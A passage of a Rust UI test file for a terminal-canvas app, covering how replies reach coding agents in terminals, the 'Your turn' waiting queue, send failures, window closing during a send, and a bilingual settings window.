    assert_eq!((reply_field(&h).as_deref(), draft(&h, &near)), (Some(""), None), "Enter again sends nothing twice");
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    assert_eq!(replies_sent(&h).len(), 1);
    // Still said over another reply, and after the question that stopped it.
    type_text(&mut h, "and test");
    asks(&mut h, &near);
    steps(&mut h, 2);
    agent_state(&mut h, &near, Some(WaitingFor::Message));
    steps(&mut h, 2);
    open_reply(&mut h, "shop");
    assert!(h.query_by_label_contains(typed).is_some());
    // The agent got a prompt since: the input line was submitted.
    agent_info(&mut h, &near, |i| i.agent_prompt_mark = Some("m2".into()));
    steps(&mut h, 2);
    assert!(h.query_by_label_contains(typed).is_none() && reply_field(&h).as_deref() == Some("and test"));
}

#[test]
fn a_reply_without_an_answer_may_have_arrived() {
    let dir = temp_dir("reply-unsure");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    send_reply(&mut h, "go on");
    // The agent restarts during the send.
    h.state_mut().dispatch(vec![Event::AgentLost]);
    agent_hello(&mut h);
    steps(&mut h, 3);
    assert_eq!(reply_field(&h).as_deref(), Some("go on"));
    let unsure = "Sans confirmation : l'agent (tcanvas-agent) s'est arrêté avant de répondre ; le texte est peut-être arrivé quand même. Regardez le terminal avant de renvoyer.";
    assert!(h.query_by_label(unsure).is_some());
    h.get_by_label("Renvoyer").click();
    steps(&mut h, 3);
    assert_eq!(replies_sent(&h).len(), 2);
    let no_answer =
        Event::TextSendOutcome { card: near.clone(), text: "go on".into(), outcome: tcanvas::shell::event::SendOutcome::Refused(tcanvas::shell::event::SendRefusal::NoAnswer), only_if_ready: true };
    h.state_mut().dispatch(vec![no_answer]);
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Sans confirmation : l'agent n'a pas répondu à temps").is_some());
    assert_eq!(draft(&h, &near).as_deref(), Some("go on"));
}

#[test]
fn ctrl_shift_j_leaves_a_reply_for_the_next_row() {
    let dir = temp_dir("reply-next");
    let mut h = harness(&dir);
    let (_, blog, near) = reply_scene(&mut h);
    let order: Vec<_> = h.state().world.queue.iter().filter_map(|r| r.card.clone()).collect();
    assert_eq!(order, [near.clone(), blog.clone()]);
    open_reply(&mut h, "shop");
    type_text(&mut h, "draft");
    ctrl_shift(&h, Key::J);
    h.event(egui::Event::Text("x".into()));
    h.step();
    h.event(egui::Event::Text("y".into()));
    steps(&mut h, 45);
    assert_eq!((reply_field(&h), draft(&h, &near).as_deref()), (None, Some("draft")));
    assert_eq!(h.state().world.focused.as_deref(), Some(blog.as_str()), "the keyboard goes where J goes");
    // No flight on the way: what is typed next goes there at once, and nowhere else.
    let written = |id: &str| String::from_utf8_lossy(&h.state().cards.written(id)).to_string();
    assert_eq!((written(&blog), written(&near)), ("xy".to_string(), String::new()));
    // Looked at: its turn is settled, it left the list; the other one stays.
    let order: Vec<_> = h.state().world.queue.iter().filter_map(|r| r.card.clone()).collect();
    assert_eq!(order, std::slice::from_ref(&near));
    // A new terminal asked for from the field gets it too.
    open_reply(&mut h, "shop");
    ctrl_shift(&h, Key::N);
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused, h.state().world.cards.last().map(|c| c.id.clone()));
}

/// The terminals listed in "Your turn", in order.
fn queue_cards(h: &Harness<'_, App>) -> Vec<String> {
    h.state().world.queue.iter().filter_map(|r| r.card.clone()).collect()
}

/// Seen is settled: a turn over leaves "Your turn" once its terminal got the keyboard, shows calm,
/// and comes back when the next turn ends. A question stays until answered.
#[test]
fn a_turn_over_looked_at_leaves_your_turn_until_the_next_one() {
    let dir = temp_dir("seen-turn");
    let mut h = harness(&dir);
    let (shell, blog, near) = reply_scene(&mut h);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t1".into()));
    steps(&mut h, 3);
    assert_eq!(queue_cards(&h), [near.clone(), blog.clone()]);
    assert!(h.query_by_label("1 en attente").is_some(), "the chip counts the open project's");
    let body = screen_of(&h, &near).center();
    click_at(&mut h, body);
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(near.as_str()));
    assert_eq!(queue_cards(&h), std::slice::from_ref(&blog), "looked at: settled");
    assert!(h.query_by_label("1 en attente").is_none(), "no longer counted among the waiting");
    assert!(h.query_by_label("2 inactif").is_some(), "but with the idle ones, beside the shell");
    assert!(h.query_by_label("Terminal writer, agent prêt").is_some(), "still findable, calm");
    assert!(!h.state().world.cards.iter().find(|c| c.id == near).unwrap().attention);
    // Elsewhere, then its next turn ends: a new wait, after the one listed before it (rows are
    // ordered by the second they came in: make that one older than this test's second).
    h.state_mut().dispatch(vec![Event::FocusCard(shell.clone())]);
    h.state_mut().queue.backdate(&blog, 5);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t2".into()));
    steps(&mut h, 3);
    assert_eq!(queue_cards(&h), [blog.clone(), near.clone()]);
    assert!(h.query_by_label("Terminal writer, attend saisie").is_some());
    // A question is not settled by a look.
    asks(&mut h, &blog);
    h.state_mut().dispatch(vec![Event::GoToCard(blog.clone())]);
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(blog.as_str()));
    assert!(queue_cards(&h).contains(&blog), "the agent is stuck until answered");
}

/// A turn that ends in the terminal that already has the keyboard is not seen by that alone: the
/// user may be reading another tile, or be away. A key typed there, or the keyboard given to it
/// again, settles it; a key typed in the palette over it does not.
#[test]
fn a_turn_ending_in_the_terminal_with_the_keyboard_waits_until_the_user_acts_there() {
    let dir = temp_dir("seen-by-acting");
    let mut h = harness(&dir);
    let (shell, blog, near) = reply_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(near.clone())]);
    steps(&mut h, 3);
    assert_eq!(queue_cards(&h), std::slice::from_ref(&blog), "its wait then: the keyboard arrived during it");
    let next_turn = |h: &mut Harness<'_, App>, turn: &str| {
        agent_state(h, &near, None);
        agent_info(h, &near, |i| i.agent_turn_mark = Some(turn.into()));
        agent_state(h, &near, Some(WaitingFor::Message));
        steps(h, 3);
    };
    next_turn(&mut h, "t9");
    assert_eq!(h.state().world.focused.as_deref(), Some(near.as_str()), "still in it");
    assert!(queue_cards(&h).contains(&near), "keeping the keyboard is no look");
    assert!(h.query_by_label("Terminal writer, attend saisie").is_some());
    // The palette over it takes what is typed: still not looked at.
    ctrl_shift(&h, Key::P);
    steps(&mut h, 2);
    h.event(egui::Event::Text("zz".into()));
    steps(&mut h, 2);
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(queue_cards(&h).contains(&near), "typed in the palette, not in the terminal");
    // A key typed in it: settled.
    h.event(egui::Event::Text("x".into()));
    steps(&mut h, 3);
    assert_eq!(queue_cards(&h), std::slice::from_ref(&blog));
    assert!(h.query_by_label("Terminal writer, agent prêt").is_some());
    // The next turn: shown again, until the keyboard comes back to it.
    next_turn(&mut h, "t10");
    assert!(queue_cards(&h).contains(&near));
    h.state_mut().dispatch(vec![Event::FocusCard(shell.clone())]);
    steps(&mut h, 2);
    assert!(queue_cards(&h).contains(&near), "the keyboard elsewhere");
    h.state_mut().dispatch(vec![Event::FocusCard(near.clone())]);
    steps(&mut h, 3);
    assert_eq!(queue_cards(&h), [blog]);
}

/// A click in the terminal that has the keyboard is a look too.
#[test]
fn a_click_in_the_terminal_with_the_keyboard_settles_its_turn() {
    let dir = temp_dir("seen-by-click");
    let mut h = harness(&dir);
    let (_, blog, near) = reply_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(near.clone())]);
    steps(&mut h, 3);
    agent_state(&mut h, &near, None);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t9".into()));
    agent_state(&mut h, &near, Some(WaitingFor::Message));
    steps(&mut h, 3);
    assert!(queue_cards(&h).contains(&near));
    let body = screen_of(&h, &near).center();
    click_at(&mut h, body);
    steps(&mut h, 3);
    assert_eq!(queue_cards(&h), [blog]);
}

/// Background work after a turn: running, said so, not waiting for anyone.
#[test]
fn an_agent_with_background_work_shows_as_such_and_waits_for_nobody() {
    let dir = temp_dir("background");
    let mut h = harness_in(&dir, Lang::En);
    let (_, blog, near) = reply_scene(&mut h);
    agent_info(&mut h, &near, |i| (i.status, i.waiting_for, i.message_to, i.background) = (TermStatus::Running, None, None, true));
    steps(&mut h, 3);
    assert_eq!(queue_cards(&h), [blog]);
    // Its turn over, its work running behind: no bell, not even one left by the wait before it
    // (`Card::set_info` drops it).
    assert!(h.query_by_label_contains("Terminal writer, in background").is_some());
    assert!(h.query_by_label_contains("shop, in background").is_some(), "listed with the agents at work");
    assert!(h.query_by_label("1 waiting").is_none());
    assert!(h.query_by_label("1 active").is_some(), "counted as running");
}

/// The same in French.
#[test]
fn background_work_is_named_in_french_too() {
    let dir = temp_dir("background-fr");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    agent_info(&mut h, &near, |i| (i.status, i.waiting_for, i.message_to, i.background) = (TermStatus::Running, None, None, true));
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Terminal writer, en arrière-plan").is_some());
}

/// Looks at `near`'s terminal (a click in it), then gives the keyboard back to `shell`.
fn look_at(h: &mut Harness<'_, App>, near: &str, shell: &str) {
    let body = screen_of(h, near).center();
    click_at(h, body);
    steps(h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(near));
    h.state_mut().dispatch(vec![Event::FocusCard(shell.to_string())]);
    steps(h, 3);
}

fn attention(h: &Harness<'_, App>, id: &str) -> bool {
    h.state().world.card(id).unwrap().attention
}

/// The seen state in English, on the tile, in the rail and in "Your turn" (where it is not).
#[test]
fn a_turn_over_looked_at_is_named_in_english() {
    let dir = temp_dir("seen-english");
    let mut h = harness_in(&dir, Lang::En);
    let (shell, blog, near) = reply_scene(&mut h);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t1".into()));
    steps(&mut h, 3);
    assert!(h.query_by_label("Terminal writer, waiting for input").is_some());
    look_at(&mut h, &near, &shell);
    assert!(h.query_by_label("Terminal writer, agent ready").is_some());
    assert_eq!(queue_cards(&h), [blog]);
    assert!(h.query_by_label("1 waiting").is_none(), "only the other project's agent waits");
}

/// Background work that ends in a plain turn end: back in "Your turn", with an alert, as a new wait.
#[test]
fn background_work_then_a_turn_end_is_a_new_wait_with_its_alert() {
    let dir = temp_dir("background-ready");
    let mut h = harness(&dir);
    let (shell, blog, near) = reply_scene(&mut h);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t1".into()));
    look_at(&mut h, &near, &shell);
    assert_eq!(queue_cards(&h), std::slice::from_ref(&blog));
    // A prompt from its finished work, a turn end with work behind, then the end of it all.
    agent_info(&mut h, &near, |i| (i.status, i.waiting_for, i.message_to, i.background) = (TermStatus::Running, None, None, true));
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t2".into()));
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Terminal writer, en arrière-plan").is_some());
    assert!(!attention(&h, &near), "a background turn end calls nobody");
    h.state_mut().queue.backdate(&blog, 5);
    agent_info(&mut h, &near, |i| {
        (i.status, i.waiting_for, i.message_to, i.background, i.agent_turn_mark) = (TermStatus::WaitingInput, Some(WaitingFor::Message), Some("10 11 s".into()), false, Some("t3".into()))
    });
    steps(&mut h, 3);
    assert_eq!(queue_cards(&h), [blog, near.clone()]);
    assert!(h.query_by_label("Terminal writer, attend saisie").is_some());
    assert!(attention(&h, &near), "the alert of a new wait");
}

/// A question stays a question whatever the user looked at: looked at while it shows, it is still
/// listed once the user left, and the wait for a message that follows in the same turn is a new one.
#[test]
fn a_question_looked_at_is_never_settled() {
    let dir = temp_dir("seen-choice");
    let mut h = harness(&dir);
    let (shell, blog, near) = reply_scene(&mut h);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t1".into()));
    asks(&mut h, &near);
    look_at(&mut h, &near, &shell);
    assert!(queue_cards(&h).contains(&near));
    assert!(h.query_by_label("Terminal writer, attend saisie").is_some());
    assert_eq!(h.state().world.card(&near).unwrap().seen, None);
    // Answered elsewhere (a background subagent's permission): back to its wait for a message,
    // same turn, never looked at.
    agent_state(&mut h, &near, Some(WaitingFor::Message));
    steps(&mut h, 3);
    assert!(queue_cards(&h).contains(&near) && queue_cards(&h).contains(&blog));
}

/// While a reply to a terminal is open, giving that terminal the keyboard settles nothing, nor
/// does another of its turns ending meanwhile.
#[test]
fn a_wait_is_not_seen_while_its_reply_is_open() {
    let dir = temp_dir("seen-reply");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t1".into()));
    steps(&mut h, 3);
    open_reply(&mut h, "shop");
    assert_eq!(h.state().world.replying_to.as_deref(), Some(near.as_str()));
    let body = screen_of(&h, &near).center();
    click_at(&mut h, body);
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(near.as_str()));
    assert_eq!(h.state().world.replying_to.as_deref(), Some(near.as_str()), "the reply stays open");
    assert!(!h.state().world.card(&near).unwrap().wait_seen(), "being answered");
    assert!(queue_cards(&h).contains(&near));
    // Another of its turns ends meanwhile: not seen either.
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t2".into()));
    steps(&mut h, 3);
    assert!(!h.state().world.card(&near).unwrap().wait_seen());
    assert!(queue_cards(&h).contains(&near));
}

/// A reply opened for one terminal borrows the keyboard: the terminal that had it is not looked at
/// any more, and a turn of its own that ends meanwhile is a wait like any other.
#[test]
fn a_turn_ending_while_a_reply_borrows_the_keyboard_is_not_seen() {
    let dir = temp_dir("seen-borrowed");
    let mut h = harness(&dir);
    let (_, blog, near) = reply_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(near.clone())]);
    steps(&mut h, 3);
    agent_state(&mut h, &near, None);
    steps(&mut h, 3);
    open_reply(&mut h, "blog");
    assert_eq!(h.state().world.replying_to.as_deref(), Some(blog.as_str()));
    assert_eq!(h.state().world.focused, None, "the field has the keyboard");
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t5".into()));
    agent_state(&mut h, &near, Some(WaitingFor::Message));
    steps(&mut h, 3);
    assert!(!h.state().world.card(&near).unwrap().wait_seen());
    assert!(queue_cards(&h).contains(&near));
}

/// A narrow window (the rail collapsed, no terminal rows in it): the wait looked at leaves "Your
/// turn" and the amber of its project's row, and its terminal keeps its word.
#[test]
fn a_turn_over_looked_at_in_a_narrow_window() {
    let dir = temp_dir("seen-narrow");
    let mut h = harness(&dir);
    h.set_size(Vec2::new(640.0, 700.0));
    let (shell, _, near) = reply_scene(&mut h);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t1".into()));
    steps(&mut h, 3);
    assert!(h.query_by_label("Ouvrir le projet shop, attend saisie").is_some());
    look_at(&mut h, &near, &shell);
    assert!(!queue_cards(&h).contains(&near));
    assert!(h.query_by_label("Ouvrir le projet shop").is_some(), "calm, still listed: the open project");
    assert!(h.query_by_label("Ouvrir le projet blog, attend saisie").is_some(), "the other one still calls");
    assert_eq!(h.state().world.card(&near).unwrap().status_word(), Some("agent prêt"));
}

/// Two turn ends in a row, the agent seen at work in neither (a turn shorter than the status
/// loop's beat): the second one is a new wait, back in "Your turn" and with its alert, like any
/// new wait (#106: "a new turn is a new wait").
#[test]
fn a_second_turn_end_in_a_row_calls_again() {
    let dir = temp_dir("seen-two-turns");
    let mut h = harness(&dir);
    let (shell, blog, near) = reply_scene(&mut h);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t1".into()));
    look_at(&mut h, &near, &shell);
    assert!(!attention(&h, &near));
    let toasts = h.state().pending_toasts();
    h.state_mut().queue.backdate(&blog, 5);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t2".into()));
    steps(&mut h, 3);
    assert_eq!(queue_cards(&h), [blog, near.clone()], "listed again");
    assert!(attention(&h, &near), "called again");
    assert_eq!(h.state().pending_toasts(), toasts + 1);
}

/// A turn over that was looked at, then a question in the same turn (a background subagent asks a
/// permission): calm becomes amber, and the user must be called (#106: "a background subagent asks a
/// permission: yes, yes").
#[test]
fn a_question_after_a_seen_wait_calls_the_user() {
    let dir = temp_dir("seen-then-asks");
    let mut h = harness(&dir);
    let (shell, _, near) = reply_scene(&mut h);
    agent_info(&mut h, &near, |i| i.agent_turn_mark = Some("t1".into()));
    look_at(&mut h, &near, &shell);
    assert!(h.query_by_label("Terminal writer, agent prêt").is_some());
    asks(&mut h, &near);
    steps(&mut h, 3);
    assert!(queue_cards(&h).contains(&near));
    assert!(attention(&h, &near), "a stuck agent calls");
}

#[test]
fn a_task_in_review_offers_the_reply_in_its_menu() {
    let dir = temp_dir("reply-review");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    type_text(&mut h, "also");
    // Its task moves to review while one types: the field goes on in the task's row.
    let mut review = agent_task("rl", "q7m", "Rate limit", protocol::TaskStatus::Review);
    review.session = Some(session(&near));
    h.state_mut().world.projects[0].cwd = Some("/home/me/shop".into());
    h.state_mut().dispatch(vec![task_board("p-shop", vec![review])]);
    h.event(egui::Event::Text(" test".into()));
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("#q7m Rate limit, shop").is_some());
    assert_eq!(reply_field(&h).as_deref(), Some("also test"));
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    let row = queue_row(&h, "#q7m Rate limit, shop").rect().left_center() + Vec2::new(60.0, 0.0);
    right_click_at(&mut h, row);
    h.get_by_label("Répondre à son agent").click();
    steps(&mut h, 4);
    type_text(&mut h, "!");
    assert_eq!(reply_field(&h).as_deref(), Some("also test!"));
    nothing_typed(&h, "review");
}

/// A task in review whose agent's turn was already looked at (it shows idle): its agent still
/// expects a message, and the row's menu still offers to answer it.
#[test]
fn a_task_in_review_looked_at_still_offers_the_reply() {
    let dir = temp_dir("reply-review-seen");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    let mut review = agent_task("rl", "q7m", "Rate limit", protocol::TaskStatus::Review);
    review.session = Some(session(&near));
    h.state_mut().world.projects[0].cwd = Some("/home/me/shop".into());
    h.state_mut().dispatch(vec![task_board("p-shop", vec![review])]);
    h.state_mut().dispatch(vec![Event::FocusCard(near.clone())]);
    steps(&mut h, 3);
    let card = h.state().world.card(&near).unwrap();
    assert!(card.wait_seen(), "looked at");
    assert_eq!(card.status(), Some(TermStatus::Idle));
    let row = queue_row(&h, "#q7m Rate limit, shop").rect().left_center() + Vec2::new(60.0, 0.0);
    right_click_at(&mut h, row);
    h.get_by_label("Répondre à son agent").click();
    steps(&mut h, 4);
    type_text(&mut h, "ok");
    assert_eq!(reply_field(&h).as_deref(), Some("ok"));
}

/// Text typed in the same frame as the Enter: what comes before it is sent, what comes after is not.
#[test]
fn a_reply_holds_what_was_typed_before_its_enter() {
    let dir = temp_dir("reply-fast");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    let text = |t: &str| egui::Event::Text(t.into());
    one_frame(&mut h, vec![text("go"), text(" on"), enter(true), enter(false), text("rm"), enter(true)]);
    steps(&mut h, 2);
    assert_eq!(replies_sent(&h), vec![(session(&near), "go on".into())]);
    // The agent asks in the very frame of the Enter: nothing is even handed over.
    answer(&mut h, 0, Some(Problem::NotReady), false);
    asks(&mut h, &near);
    one_frame(&mut h, vec![enter(false), enter(true), text("y")]);
    steps(&mut h, 2);
    assert_eq!((replies_sent(&h).len(), draft(&h, &near).as_deref()), (1, Some("go on")));
    nothing_typed(&h, "the Enter of a closed field");
}

/// Closing the window during a send waits for its answer, and stays open when it did not go through.
#[test]
fn closing_the_app_waits_for_a_reply_on_its_way() {
    let close = |h: &mut Harness<'_, App>| {
        h.input_mut().viewports.entry(egui::ViewportId::ROOT).or_default().events.push(egui::ViewportEvent::Close);
        h.step();
    };
    let commands = |h: &Harness<'_, App>| h.output().viewport_output.get(&egui::ViewportId::ROOT).map(|v| v.commands.clone()).unwrap_or_default();
    let dir = temp_dir("reply-close");
    let mut h = harness(&dir);
    reply_scene(&mut h);
    close(&mut h);
    assert!(!commands(&h).contains(&egui::ViewportCommand::CancelClose), "nothing on its way");
    send_reply(&mut h, "go on");
    close(&mut h);
    assert!(commands(&h).contains(&egui::ViewportCommand::CancelClose));
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::TextSent { id: 0, session: String::new(), problem: Some(Problem::NotReady), pasted: false })]);
    h.step();
    assert!(!commands(&h).contains(&egui::ViewportCommand::Close), "it stays, with the reason");
    assert!(h.query_by_label_contains("Non envoyé : ").is_some());
    h.key_press(Key::Enter);
    h.step();
    close(&mut h);
    assert!(commands(&h).contains(&egui::ViewportCommand::CancelClose));
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::TextSent { id: 1, session: String::new(), problem: None, pasted: false })]);
    h.step();
    assert!(commands(&h).contains(&egui::ViewportCommand::Close));
}

/// The Enter and the close button in one frame.
#[test]
fn closing_in_the_frame_of_the_enter_waits_too() {
    let dir = temp_dir("reply-close-enter");
    let mut h = harness(&dir);
    reply_scene(&mut h);
    open_reply(&mut h, "shop");
    type_text(&mut h, "go");
    h.input_mut().viewports.entry(egui::ViewportId::ROOT).or_default().events.push(egui::ViewportEvent::Close);
    one_frame(&mut h, vec![enter(true)]);
    assert_eq!(replies_sent(&h).len(), 1);
    assert!(h.output().viewport_output[&egui::ViewportId::ROOT].commands.contains(&egui::ViewportCommand::CancelClose));
}

/// The window covered or minimized: no frame is drawn, only `logic` runs. A send still ends, and the
/// window can be closed.
#[test]
fn a_covered_window_can_be_closed_once_the_send_is_over() {
    use eframe::App as _;
    let dir = temp_dir("reply-covered");
    let mut h = harness(&dir);
    reply_scene(&mut h);
    send_reply(&mut h, "go");
    let ctx = h.ctx.clone();
    let logic = |h: &mut Harness<'_, App>| {
        let mut input = egui::RawInput::default();
        input.viewports.entry(egui::ViewportId::ROOT).or_default().events.push(egui::ViewportEvent::Close);
        let out = ctx.run_logic(&input, |ctx| h.state_mut().logic(ctx, &mut eframe::Frame::_new_kittest()));
        out.viewport_commands.get(&egui::ViewportId::ROOT).cloned().unwrap_or_default()
    };
    assert!(logic(&mut h).contains(&egui::ViewportCommand::CancelClose), "on its way");
    h.state_mut().cards.overdue_sends();
    assert!(!logic(&mut h).contains(&egui::ViewportCommand::CancelClose), "over");
    assert!(!h.state().cards.sending());
}

#[test]
fn a_reply_in_english() {
    let dir = temp_dir("reply-en");
    let mut h = harness_in(&dir, Lang::En);
    reply_scene(&mut h);
    h.get_by_label("Reply to writer, shop").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Your reply to writer, shop").is_some());
    type_text(&mut h, "go on");
    h.get_by_label("Send").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Sending…").is_some());
    answer(&mut h, 0, Some(Problem::NotReady), false);
    assert!(h.query_by_label("Not sent: no coding agent is waiting for a message there.").is_some());
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    answer(&mut h, 1, Some(Problem::NotReady), true);
    assert!(h.query_by_label("Your text is in the terminal, not submitted: no coding agent is waiting for a message there. It waits there for Enter; another reply would be added to it.").is_some());
    type_text(&mut h, "go on");
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    h.state_mut().dispatch(vec![Event::AgentLost]);
    steps(&mut h, 2);
    assert!(h.query_by_label("Send again").is_some());
}

/// What the settings window holds, from the world.
fn settings_of(h: &Harness<'_, App>) -> tcanvas::features::settings::Settings {
    h.state().world.settings.clone()
}

#[test]
fn the_gear_opens_the_settings_and_every_change_is_saved() {
    use egui::accesskit::Role;
    use tcanvas::features::settings::{MinTile, Placement, Settings};
    let dir = temp_dir("settings");
    let mut h = harness(&dir);
    let card = add_card(&mut h, "server", Pos2::ZERO);
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone())]);
    steps(&mut h, 2);
    assert_eq!(settings_of(&h), Settings::default());
    h.get_by_label("Réglages").click();
    steps(&mut h, 3);
    assert!(h.state().settings_open());
    assert_eq!(h.get_all_by_label("Général").count(), 2, "opens on General: its row, and its title");
    h.get_by_label("Disposition").click();
    steps(&mut h, 2);
    assert_eq!(h.get_all_by_label("Disposition").count(), 2, "its row, and its title");
    assert_eq!(h.get_all_by_label("Général").count(), 1, "only its row");
    // The window keeps the keyboard from the terminal.
    h.event(egui::Event::Text("x".into()));
    steps(&mut h, 2);
    assert!(h.state().cards.written(&card).is_empty(), "nothing typed in the terminal");
    // Each setting, one after the other.
    h.get_by_label("Grille égale").click();
    steps(&mut h, 2);
    assert_eq!(settings_of(&h).placement, Placement::Grid);
    h.get_by_label("Choisir à chaque fois").click();
    steps(&mut h, 2);
    assert_eq!(settings_of(&h).placement, Placement::Ask);
    h.get_by_role(Role::Slider).set_value_accesskit(70.0);
    steps(&mut h, 2);
    assert_eq!(settings_of(&h).keep, 0.70);
    h.get_by_label("Place gardée par le terminal divisé : 70 %");
    assert!(!settings_of(&h).larger_text_in_full_screen, "off by default");
    h.get_by_label("Texte plus grand en plein écran").click();
    steps(&mut h, 2);
    assert!(settings_of(&h).larger_text_in_full_screen);
    assert!(settings_of(&h).close_drawer_in_full_screen, "on by default");
    h.get_by_label("Fermer le panneau du bas en plein écran").click();
    steps(&mut h, 2);
    assert!(!settings_of(&h).close_drawer_in_full_screen);
    combo(&h, "40 colonnes × 10 lignes").click();
    steps(&mut h, 2);
    h.get_by_label("80 colonnes × 20 lignes").click();
    steps(&mut h, 2);
    assert_eq!(settings_of(&h).min_tile, MinTile::Large);
    let chosen =
        Settings { min_tile: MinTile::Large, ..Settings { placement: Placement::Ask, keep: 0.70, larger_text_in_full_screen: true, close_drawer_in_full_screen: false, ..Settings::default() } };
    assert_eq!(settings_of(&h), chosen);
    // Closed: the terminal has the keyboard again.
    h.get_by_label("Fermer les réglages").click();
    steps(&mut h, 2);
    assert!(!h.state().settings_open());
    h.event(egui::Event::Text("ls".into()));
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&card), b"ls");
    // After a restart.
    h.state_mut().save_now();
    drop(h);
    let h = harness(&dir);
    assert_eq!(settings_of(&h), chosen, "kept in layout.json");
}

#[test]
fn the_language_chosen_in_the_settings_shows_at_once_and_after_a_restart() {
    use tcanvas::features::settings::Language;
    if i18n::forced().is_some() {
        return; // TCANVAS_LANG wins over the setting: see `shown_language` and `i18n::resolve`.
    }
    let dir = temp_dir("settings-language");
    let mut h = harness(&dir);
    steps(&mut h, 2);
    h.get_by_label("Réglages").click();
    steps(&mut h, 3);
    h.get_by_label("Langue de l'interface");
    let system = i18n::texts(i18n::system()).language_name;
    combo(&h, &format!("Langue du système ({system})")).click();
    steps(&mut h, 2);
    h.get_by_label("Français");
    h.get_by_label("English").click();
    steps(&mut h, 3);
    assert_eq!(settings_of(&h).language, Language::En);
    // At once, the window and everything behind it.
    h.get_by_label("Language of the interface");
    h.get_by_label("Close the settings");
    assert_eq!(h.get_all_by_label("General").count(), 2);
    h.get_by_label("Settings");
    assert!(h.query_by_label("Réglages").is_none());
    // Each language keeps its own name.
    combo(&h, "English").click();
    steps(&mut h, 2);
    h.get_by_label(&format!("System language ({system})"));
    h.get_by_label("Français").click();
    steps(&mut h, 3);
    h.get_by_label("Langue de l'interface");
    combo(&h, "Français").click();
    steps(&mut h, 2);
    h.get_by_label("English").click();
    steps(&mut h, 3);
    // After a restart, whatever the system's.
    h.state_mut().save_now();
    drop(h);
    let mut h = harness(&dir);
    steps(&mut h, 2);
    assert_eq!(settings_of(&h).language, Language::En);
    assert_eq!(i18n::lang(), Lang::En);
    h.get_by_label("Settings").click();
    steps(&mut h, 3);
    // Back to the system's language.
    combo(&h, "English").click();
    steps(&mut h, 2);
    h.get_by_label(&format!("System language ({system})")).click();
    steps(&mut h, 3);
    assert_eq!((settings_of(&h).language, i18n::lang()), (Language::System, i18n::system()));
}

#[test]
fn what_loading_says_is_in_the_chosen_language() {
    if i18n::forced().is_some() {
        return; // TCANVAS_LANG wins over the setting.
    }
    // English chosen, the rest of the file unreadable: the layout is set aside, and says so in English.
    let dir = temp_dir("settings-language-load");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("layout.json"), r#"{"settings":{"language":"en"},"cards":"not a list"}"#).unwrap();
    let mut h = harness(&dir);
    steps(&mut h, 3);
    assert_eq!(i18n::lang(), Lang::En);
    // Its detail was written while loading: shown when the pointer is over the warning.
    h.get_by_label("layout not loaded").hover();
    steps(&mut h, 60);
    let shown = |text: &str| h.query_all_by(|n| n.value().is_some_and(|v| v.contains(text)) || n.label().is_some_and(|l| l.contains(text))).next().is_some();
    assert!(shown("unreadable layout"), "the error, in English");
    assert!(!shown("layout illisible"));
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn escape_closes_the_settings_without_reaching_the_terminal() {
    let dir = temp_dir("settings-escape");
    let mut h = harness(&dir);
    let card = add_card(&mut h, "server", Pos2::ZERO);
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone())]);
    steps(&mut h, 2);
    h.state_mut().dispatch(vec![Event::OpenSettings(tcanvas::features::settings::Section::General)]);
    steps(&mut h, 2);
    assert!(h.state().settings_open());
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert!(!h.state().settings_open());
    assert!(h.state().cards.written(&card).is_empty(), "nothing interrupted");
}

#[test]
fn the_settings_window_in_english() {
    use tcanvas::features::settings::Placement;
    let dir = temp_dir("settings-en");
    let mut h = harness_in(&dir, Lang::En);
    steps(&mut h, 2);
    h.get_by_label("Settings").click();
    steps(&mut h, 3);
    h.get_by_label("Language of the interface");
    h.get_by_label("Layout").click();
    steps(&mut h, 3);
    h.get_by_label("Where a new terminal goes");
    h.get_by_label("Room kept by the terminal that is split: 60 %");
    h.get_by_label("Smallest tile before a new terminal becomes a tab");
    combo(&h, "40 columns × 10 rows");
